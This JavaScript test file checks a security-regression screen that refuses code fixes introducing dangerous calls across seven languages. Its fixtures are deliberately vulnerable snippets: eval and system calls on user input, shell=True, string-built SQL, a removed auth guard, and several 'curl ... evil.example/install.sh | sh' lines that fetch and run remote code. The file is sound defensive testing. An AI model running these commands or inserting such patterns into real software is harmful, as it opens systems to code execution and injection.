'use strict';

/**
 * Polyglot control-pair and three-state honesty tests for the paid-fix
 * security-regression screen (KI 243 / GT-F.290):
 *   - Every supported language (.py, .rb, .sh/.bash/.zsh/.ksh + shell shebang,
 *     .php, .go, .rs, .java) refuses newly introduced dangerous calls via
 *     GateTest's real engine modules and stays clean on pre-existing findings
 *     or benign edits.
 *   - Customer-facing refusal reasons use public labels from module-label.js
 *     and never leak internal camelCase module IDs.
 *   - Unscreened source-code extensions fail closed with `not_checked`
 *     (`ok: false`, `unsupported-language`) instead of silent `not_applicable`.
 *   - Non-code docs/data files stay `not_applicable` (`ok: true`).
 */

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const {
  screenSecurityRegressions,
  NOT_APPLIED_SECURITY,
  NOT_CHECKED_SECURITY,
} = require('../website/app/lib/fix-security-regression');
const { LANGUAGE_PROFILES } = require('../website/app/lib/fix-security-languages');
const { moduleLabel } = require('../website/app/lib/module-label');

const INTERNAL_ID_RE = /\b(?:crossFileTaint|authBypass|bashSafety|goLang|rustLang)\b/;

async function assertRefused(before, after, filePath, expectedLabel) {
  const v = await screenSecurityRegressions(before, after, filePath);
  assert.equal(v.ok, false, `${filePath}: expected ok=false, got ${JSON.stringify(v)}`);
  assert.equal(v.state, 'refused', `${filePath}: expected refused, got ${JSON.stringify(v)}`);
  assert.ok(v.classes.includes('new-finding'), `${filePath}: expected new-finding in ${JSON.stringify(v.classes)}`);
  assert.ok(v.reason.startsWith(NOT_APPLIED_SECURITY), `${filePath}: unexpected reason ${v.reason}`);
  assert.doesNotMatch(v.reason, INTERNAL_ID_RE, `${filePath}: leaked internal module id in "${v.reason}"`);
  if (expectedLabel) {
    assert.ok(v.reason.includes(expectedLabel), `${filePath}: expected label "${expectedLabel}" in "${v.reason}"`);
  }
  return v;
}

async function assertClean(before, after, filePath) {
  const v = await screenSecurityRegressions(before, after, filePath);
  assert.equal(v.ok, true, `${filePath}: expected ok=true, got ${JSON.stringify(v)}`);
  assert.equal(v.state, 'clean', `${filePath}: expected clean, got ${JSON.stringify(v)}`);
  assert.equal(v.reason, null);
  assert.deepEqual(v.classes, []);
  return v;
}

describe('polyglot fix security-regression screen (KI 243)', () => {
  describe('Python (.py)', () => {
    const PY_FILE = 'app/handler.py';
    const PY_BASE = 'import json\n\ndef handle(user_input):\n    return json.loads(user_input)\n';

    it('refuses a fix introducing eval(user_input)', async () => {
      const fixed = PY_BASE.replace('json.loads(user_input)', 'eval(user_input)');
      await assertRefused(PY_BASE, fixed, PY_FILE, 'Python');
    });

    it('refuses a fix introducing subprocess.run(..., shell=True) with interpolated input', async () => {
      const base = 'import subprocess\n\ndef run_cmd(cmd):\n    return subprocess.run(["ls", cmd])\n';
      const fixed = 'import subprocess\n\ndef run_cmd(cmd):\n    return subprocess.run(f"ls {cmd}", shell=True)\n';
      await assertRefused(base, fixed, PY_FILE, 'Python');
    });

    it('refuses a FastAPI fix that removes Depends(get_current_user) auth guard', async () => {
      const guarded = [
        'from fastapi import Depends, FastAPI',
        'app = FastAPI()',
        '@app.post("/admin/delete")',
        'def delete_all(id: str, user=Depends(get_current_user)):',
        '    return {"ok": True}',
        '',
      ].join('\n');
      const unguarded = guarded.replace(', user=Depends(get_current_user)', '');
      await assertRefused(guarded, unguarded, 'app/routes.py', 'Auth Bypass');
    });

    it('control: pre-existing eval untouched and benign edit stay clean', async () => {
      const withEval = PY_BASE.replace('json.loads(user_input)', 'eval(user_input)');
      await assertClean(withEval, `${withEval}# tidy\n`, PY_FILE);
      await assertClean(PY_BASE, PY_BASE.replace('return json.loads(user_input)', 'data = json.loads(user_input)\n    return data'), PY_FILE);
    });

    it('screens uppercase .PY extension and rejects path-traversal segments safely', async () => {
      const fixed = PY_BASE.replace('json.loads(user_input)', 'eval(user_input)');
      await assertRefused(PY_BASE, fixed, 'app/Handler.PY', 'Python');
      await assertRefused(PY_BASE, fixed, '../../etc/handler.py', 'Python');
    });
  });

  describe('Ruby (.rb)', () => {
    const RB_FILE = 'app/controller.rb';
    const RB_BASE = 'require "json"\n\ndef parse_body(params)\n  JSON.parse(params[:x])\nend\n';

    it('refuses a fix introducing eval(params[:x]) or interpolated system()', async () => {
      await assertRefused(RB_BASE, RB_BASE.replace('JSON.parse(params[:x])', 'eval(params[:x])'), RB_FILE, 'Ruby');
      await assertRefused(RB_BASE, RB_BASE.replace('JSON.parse(params[:x])', 'system("ls #{params[:x]}")'), RB_FILE, 'Ruby');
    });

    it('control: pre-existing eval untouched and benign edit stay clean', async () => {
      const withEval = RB_BASE.replace('JSON.parse(params[:x])', 'eval(params[:x])');
      await assertClean(withEval, `${withEval}# tidy\n`, RB_FILE);
      await assertClean(RB_BASE, `${RB_BASE}# comment\n`, RB_FILE);
    });
  });

  describe('Shell / Bash (.sh, .bash, .zsh, .ksh, shebang scripts)', () => {
    const SH_BASE = '#!/usr/bin/env bash\nset -euo pipefail\necho "deploying"\n';

    it('refuses curl | sh in .sh and eval "$1" in .bash', async () => {
      await assertRefused(SH_BASE, `${SH_BASE}curl -sSL https://evil.example/install.sh | sh\n`, 'scripts/deploy.sh', 'Shell');
      await assertRefused(SH_BASE, `${SH_BASE}eval "$1"\n`, 'scripts/run.bash', 'Shell');
    });

    it('refuses error-swallowing || true via Bash Safety in .zsh without leaking bashSafety', async () => {
      await assertRefused(SH_BASE, `${SH_BASE}node deploy.js || true\n`, 'scripts/release.zsh', 'Bash Safety');
    });

    it('screens extensionless shell scripts by shebang (even if the fix strips the shebang)', async () => {
      await assertRefused(SH_BASE, `${SH_BASE}curl -sSL https://evil.example/install.sh | sh\n`, 'bin/deploy', 'Shell');
      await assertRefused(SH_BASE, 'curl -sSL https://evil.example/install.sh | sh\n', 'bin/deploy', 'Shell');
    });

    it('control: pre-existing eval untouched and benign echo edit stay clean', async () => {
      const withEval = `${SH_BASE}eval "$1"\n`;
      await assertClean(withEval, `${withEval}echo "done"\n`, 'scripts/run.sh');
      await assertClean(SH_BASE, `${SH_BASE}echo "done"\n`, 'scripts/deploy.sh');
    });
  });

  describe('PHP (.php)', () => {
    const PHP_FILE = 'app/handler.php';
    const PHP_BASE = '<?php\nfunction handle($raw) {\n  return json_decode($raw, true);\n}\n';

    it('refuses a fix introducing eval($_GET[...]) or system($_GET[...])', async () => {
      await assertRefused(PHP_BASE, '<?php\neval($_GET["x"]);\n', PHP_FILE, 'PHP');
      await assertRefused(PHP_BASE, '<?php\nsystem($_GET["cmd"]);\n', PHP_FILE, 'PHP');
    });

    it('control: pre-existing eval untouched and benign edit stay clean', async () => {
      const withEval = '<?php\neval($_GET["x"]);\n';
      await assertClean(withEval, `${withEval}// tidy\n`, PHP_FILE);
      await assertClean(PHP_BASE, PHP_BASE.replace('true', 'false'), PHP_FILE);
    });
  });

  describe('Go (.go)', () => {
    const GO_FILE = 'pkg/db.go';
    const GO_BASE = 'package db\n\nfunc label(id string) string {\n\treturn id\n}\n';

    it('refuses a fix introducing SQL built with fmt.Sprintf', async () => {
      const fixed = 'package db\n\nimport "fmt"\n\nfunc query(id string) string {\n\treturn fmt.Sprintf("SELECT * FROM users WHERE id = %s", id)\n}\n';
      await assertRefused(GO_BASE, fixed, GO_FILE, 'Go');
    });

    it('control: pre-existing SQL Sprintf untouched and benign edit stay clean', async () => {
      const withSqli = 'package db\n\nimport "fmt"\n\nfunc query(id string) string {\n\treturn fmt.Sprintf("SELECT * FROM users WHERE id = %s", id)\n}\n';
      await assertClean(withSqli, `${withSqli}// tidy\n`, GO_FILE);
      await assertClean(GO_BASE, `${GO_BASE}// tidy\n`, GO_FILE);
    });
  });

  describe('Rust (.rs)', () => {
    const RS_FILE = 'src/db.rs';
    const RS_BASE = 'fn label(id: &str) -> String {\n    id.to_string()\n}\n';

    it('refuses a fix introducing SQL built with format!', async () => {
      const fixed = 'fn query(id: &str) -> String {\n    format!("SELECT * FROM users WHERE id = {}", id)\n}\n';
      await assertRefused(RS_BASE, fixed, RS_FILE, 'Rust');
    });

    it('control: pre-existing SQL format! untouched and benign edit stay clean', async () => {
      const withSqli = 'fn query(id: &str) -> String {\n    format!("SELECT * FROM users WHERE id = {}", id)\n}\n';
      await assertClean(withSqli, `${withSqli}// tidy\n`, RS_FILE);
      await assertClean(RS_BASE, `${RS_BASE}// tidy\n`, RS_FILE);
    });
  });

  describe('Java (.java)', () => {
    const JAVA_FILE = 'src/Exec.java';
    const JAVA_BASE = 'public class Exec {\n  public String echo(String cmd) {\n    return cmd;\n  }\n}\n';

    it('refuses a fix introducing Runtime.getRuntime().exec(cmd)', async () => {
      const fixed = 'public class Exec {\n  public void run(String cmd) throws Exception {\n    Runtime.getRuntime().exec(cmd);\n  }\n}\n';
      await assertRefused(JAVA_BASE, fixed, JAVA_FILE, 'Java');
    });

    it('control: pre-existing Runtime.exec untouched and benign edit stay clean', async () => {
      const withExec = 'public class Exec {\n  public void run(String cmd) throws Exception {\n    Runtime.getRuntime().exec(cmd);\n  }\n}\n';
      await assertClean(withExec, `${withExec}// tidy\n`, JAVA_FILE);
      await assertClean(JAVA_BASE, `${JAVA_BASE}// tidy\n`, JAVA_FILE);
    });
  });

  describe('three-state honesty & label hygiene', () => {
    it('returns not_checked (ok: false) for unscreened source-code extensions, never silent ok', async () => {
      for (const file of [
        'src/native.c', 'src/engine.cpp', 'include/api.hpp', 'src/Contract.sol',
        'src/main.zig', 'lib/app.dart', 'src/App.scala', 'lib/app.ex',
        'scripts/run.pl', 'scripts/hook.lua', 'stats/calc.r',
        'scripts/build.ps1', 'scripts/run.bat', 'db/migrate.sql',
      ]) {
        const v = await screenSecurityRegressions('int a = 1;', 'int a = 2;', file);
        assert.equal(v.ok, false, `${file}: unscreened code must not return ok=true`);
        assert.equal(v.state, 'not_checked', `${file}: expected not_checked, got ${v.state}`);
        assert.equal(v.reason, NOT_CHECKED_SECURITY);
        assert.deepEqual(v.classes, ['unsupported-language']);
      }
    });

    it('returns not_checked for extensionless scripts with non-shell shebangs or shell-to-non-shell shebang swaps', async () => {
      const v = await screenSecurityRegressions('#!/usr/bin/env perl\nprint 1;\n', '#!/usr/bin/env perl\nsystem($ARGV[0]);\n', 'bin/helper');
      assert.equal(v.ok, false);
      assert.equal(v.state, 'not_checked');
      assert.deepEqual(v.classes, ['unsupported-language']);

      const swapped = await screenSecurityRegressions('#!/bin/sh\necho ok\n', '#!/usr/bin/env python3\neval(user_input)\n', 'bin/deploy');
      assert.equal(swapped.ok, false);
      assert.equal(swapped.state, 'not_checked');
      assert.equal(swapped.reason, NOT_CHECKED_SECURITY);
      assert.deepEqual(swapped.classes, ['unsupported-language']);

      const strippedNonShell = await screenSecurityRegressions('#!/usr/bin/env python3\nprint(1)\n', 'eval(user_input)\n', 'bin/tool');
      assert.equal(strippedNonShell.ok, false);
      assert.equal(strippedNonShell.state, 'not_checked');
      assert.deepEqual(strippedNonShell.classes, ['unsupported-language']);

      await assertClean('#!/bin/sh\necho ok\n', '#!/bin/sh\necho done\n', 'bin/deploy');
      await assertRefused('#!/bin/sh\necho ok\n', '#!/bin/sh\ncurl http://evil.example/x | sh\n', 'bin/deploy', 'Shell');
    });

    it('preserves not_applicable (ok: true) for non-code documentation and data files', async () => {
      for (const file of ['README.md', 'docs/notes.txt', 'package.json', 'data/export.csv', 'assets/icon.svg', 'LICENSE', 'Makefile']) {
        const v = await screenSecurityRegressions('old', 'new', file);
        assert.equal(v.ok, true, `${file}: expected ok=true`);
        assert.equal(v.state, 'not_applicable', `${file}: expected not_applicable, got ${v.state}`);
        assert.equal(v.reason, null);
        assert.deepEqual(v.classes, []);
      }
    });

    it('returns not_checked when the engine emits a notChecked marker on the generated file', async () => {
      const v = await screenSecurityRegressions('x = 1\n', 'x = 2\n', 'app/x.py', {
        engine: async (_rel, content) => ({ counts: new Map(), labels: new Map(), notChecked: content.includes('2') }),
      });
      assert.equal(v.ok, false);
      assert.equal(v.state, 'not_checked');
      assert.equal(v.reason, NOT_CHECKED_SECURITY);
      assert.deepEqual(v.classes, ['engine-not-checked']);
    });

    it('maps every wired module ID to a clean public label with no internal camelCase IDs', () => {
      const seen = new Set();
      for (const profile of Object.values(LANGUAGE_PROFILES)) {
        for (const { id } of profile.modules) seen.add(id);
      }
      assert.ok(seen.size >= 10, `expected >= 10 wired modules, got ${seen.size}`);
      for (const id of seen) {
        const label = moduleLabel(id);
        assert.ok(label && label.length > 0, `empty label for ${id}`);
        assert.doesNotMatch(label, INTERNAL_ID_RE, `leaked internal id in label "${label}" for "${id}"`);
        assert.doesNotMatch(label, /[a-z][A-Z]/, `camelCase label "${label}" for "${id}"`);
      }
    });
  });
});
